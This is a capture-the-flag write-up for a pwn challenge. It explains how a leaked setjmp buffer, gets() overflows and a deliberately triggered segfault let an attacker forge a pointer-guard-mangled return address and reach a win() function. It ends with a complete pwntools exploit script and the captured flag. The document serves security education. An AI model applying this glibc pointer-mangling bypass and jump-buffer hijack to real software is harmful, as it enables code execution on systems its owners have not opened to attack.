# idktheCTF 2026 - No More Crashes

Category: **Pwn**

Difficulty: **Easy**

## Intro

Not a difficult challenge, but I encountered some new stuff and felt like doing a writeup.

## Description

My programs always run into segmentation faults and it's so annoying! Luckily for me, I found a way to make segmentation faults never crash the program ever again.

## ./vuln

Running the binary shows some debug information, which looks like a memory dump containing some stack addresses and some mangled ones.

It then asks for some input on the state of the program and then asks if we want to play a coin-flip game.
Choosing 'yes', let's us play until we lose and 'no' exits the program.

Let's decompile it.

## Static Analysis

First thing to notice is that the program sets a custom signal handler for signal 11 (SIGSEGV). The handler prints a recovery attempt message and calls longjmp(env). After setting the signal handler, it calls setjmp(env) and checks its return value to determine if the program got here through normal execution or through a recovery attempt because of a crash.

### Vulnerability #1

Checking the debug function, reveals that it prints data directly from `env[0].__jumpbuf`, which is our jump buffer. This buffer contains data about restoring the execution context.

### Vulnerability #2

Then, the first input the program requests, is through `gets()` and it is read into a data section of the binary, right before the jump buffer. So we can essentially overwrite its contents.

### Vulnerability #3

The game prompt has a hidden third option besides yes and no: `idk`. Selecting this option writes the value 1 to consecutive 4-byte (DWORD) locations in the .bss section. On the third occurrence, the write overwrites part of a function pointer stored at 0x4041f8. When the program subsequently attempts to call this corrupted function pointer, it triggers a segmentation fault.

```c
qword_4041F8 = sub_401371;
v4 = 0;
while ( 1 ) {
    printf("Do you want to play a game? (yes/no) ");
    if ( !fgets(s, 8, stdin) )
        break;
        .
        .
    if ( !strncmp(s, "idk", 3uLL) ) {
        dword_4041F0[v4++] = 1;
        if ( v4 > 2 ) {
            puts("Clearly, you can't make up your mind. Let's just continue in that case.");
            break;
        }
    }
        .
        .
}
if ( qword_4041F8 )
    qword_4041F8();
```

### Vulnerability #4

This is the game's logic on the wagered tokens:

```c
tokens = 100;
seed = time(0LL);
srand(seed);
puts("Welcome to the coin flipping game!");
puts("Earn 1000000 tokens to win!");
while ( tokens && tokens <= 999999 )
{
    printf("\nBalance: %u tokens\n", tokens);
    printf("Enter wager: ");
    if ( !fgets(s, 64, stdin) )
        return v7 - __readfsqword(0x28u);
    wager = strtoll(s, 0LL, 10);
    if ( wager <= tokens )
    {
        printf("Heads or tails? (h/t) ");
        .
        .
    }
}
```

The program accepts any value that is less or equal to the current amount of tokens, but it gets a string as input, which then converts to `long long int` type using the `strtoll()` function call. The issue here is that it should be using `strtoull()`, which converts to `unsigned long long int`, but since it doesn't, we can also provide negative numbers. This way, when we lose, the program will subtract the negative value, which will increase the tokens, allowing us to reach `1000000` tokens in one try and win the game.

### Vulnerability #5

After winning the game, the program asks for a name using `gets()` again, this time on the stack.

## Attack Path

At this point I got a little sidetracked. I discovered that there is win() function that reads the flag for us, so I was trying to exploit the stack-based buffer overflow for a quick win, but I still needed a canary leak, since the binary is compiled with one, which I couldn't get.

So I went back to the original idea and the one which the challenge hints to: Overwrite the jump buffer to control the registers that will be used for restoring execution after a crash. Then we can just cause a segmentation fault to execute code.

The program is using glibc version 2.41, which uses a pointer guard for address mangling. Fortunately, we have the leaks from the debug function.

So the exploitation path is simple:

1. Read the jump buffer contents

As explained in [Vulnerability #1](#vulnerability-1), the debug info function leaks the contents of the jump buffer.

The structure of the jump buffer is the following:

| Offset | Register | Pointer mangling? |
|--------|----------|-------------------|
| 0x00   | RBX      | No                |
| 0x08   | RBP      | Yes               |
| 0x10   | R12      | No                |
| 0x18   | R13      | No                |
| 0x20   | R14      | No                |
| 0x28   | R15      | No                |
| 0x30   | RSP      | Yes               |
| 0x38   | RIP      | Yes               |

2. Calculate the pointer guard

Since we have a win() function, we only care about the rip register. We have the mangled rip from the leak and we can find the saved rip from the disassembly. The saved instruction pointer is the address immediately following the `_setjmp()` call, because that's where the execution has to resume from:
```as
0x401665:	call   0x4010c0 <_setjmp@plt>
0x40166a:	test   eax,eax
```

The saved rip is at 0x40166a in this case.

We can use these two values to reverse the mangling operation and calculate the pointer guard, like so:

```python
MASK = (1 << 64) - 1

def ror64(x, n):
    return ((x >> n) | (x << (64 - n))) & MASK

guard = ror64(mangled_rip, 17) ^ rip
```

3. Calculate mangled win()

Having the guard pointer, the mangling of the win() address is straight-forward:

```python
MASK = (1 << 64) - 1

def rol64(x, n):
    return ((x << n) | (x >> (64 - n))) & MASK

mangled_win = rol64(win ^ guard, 17)
```

4. Overwrite rip with mangled_win

We can use [Vulnerability #2](#vulnerability-2) to overwrite the jump buffer's mangled rip register with the mangled win. We write back the first seven registers exactly as they are.

5. Trigger longjump with a segfault

Finally we can use [Vulnerability #3](#vulnerability-3) to crash the program with a segfault, which will trigger the signal handler and call longjmp, effectively restoring context execution with the tampered registers. So if we did everything correctly, win() should be called after the crash.

We run the exploit and...
```
Clearly, you can't make up your mind. Let's just continue in that case.
An error has unexpectedly occurred. Recovering now.
idk{1dk_H0w_4_Cr45H_6Av3_y0U_tH3_f146_9b3ea409970ff62d11813c552}
```

we got the flag!

## Exploit

```python
#!/usr/bin/python
from pwn import *

elf = context.binary = ELF("./vuln", checksec=False)
libc = ELF("./libc.so.6", checksec=False)
context.terminal = ['alacritty', '-e']
context.encoding = 'ascii'
context.gdbinit = '~/.config/gdb/.gdbinit'

gs = \
'''
b *0x401612
'''

IP = "0.cloud.chals.io"
PORT = 31038


def start(logging='notset'):
    if args.GDB:
        return gdb.debug(elf.path, gdbscript=gs)
    elif args.REMOTE:
        return remote(IP, PORT, level=logging)
    else:
        return process(elf.path, level=logging)


def pwn():
    io = start()

    # Grab debug addresses
    debug_info = io.recvline().split()[2]

    data = bytes.fromhex(debug_info)

    addresses = [
        u64(data[i:i+8])
        for i in range(0, len(data) - 7, 8)
    ]

    log.info(f"Debug info: {[hex(addr) for addr in addresses[:8]]}")

    MASK = (1 << 64) - 1

    def ror64(x, n):
        return ((x >> n) | (x << (64 - n))) & MASK

    def rol64(x, n):
        return ((x << n) | (x >> (64 - n))) & MASK

    # Calculate pointer guard
    mangled_rip = addresses[7]
    saved_rip = 0x40166a

    guard = ror64(mangled_rip, 17) ^ 0x40166a

    log.info(f"Pointer guard: {guard:#018x}")

    # Mangle win() with pointer guard
    win = 0x401246

    mangled_win = rol64(win ^ guard, 17)

    log.info(f"Mangled win(): {hex(mangled_win)}")

    # Overwrite address with mangled win()
    payload = flat([
        "A" * 64,
        addresses[:7],
        mangled_win
    ])

    io.sendlineafter("program: ", payload)

    # Crash program
    for _ in range(3):
        io.sendlineafter("(yes/no) ", "idk")

    io.interactive()
    pause()


if __name__ == "__main__":
    pwn()
```
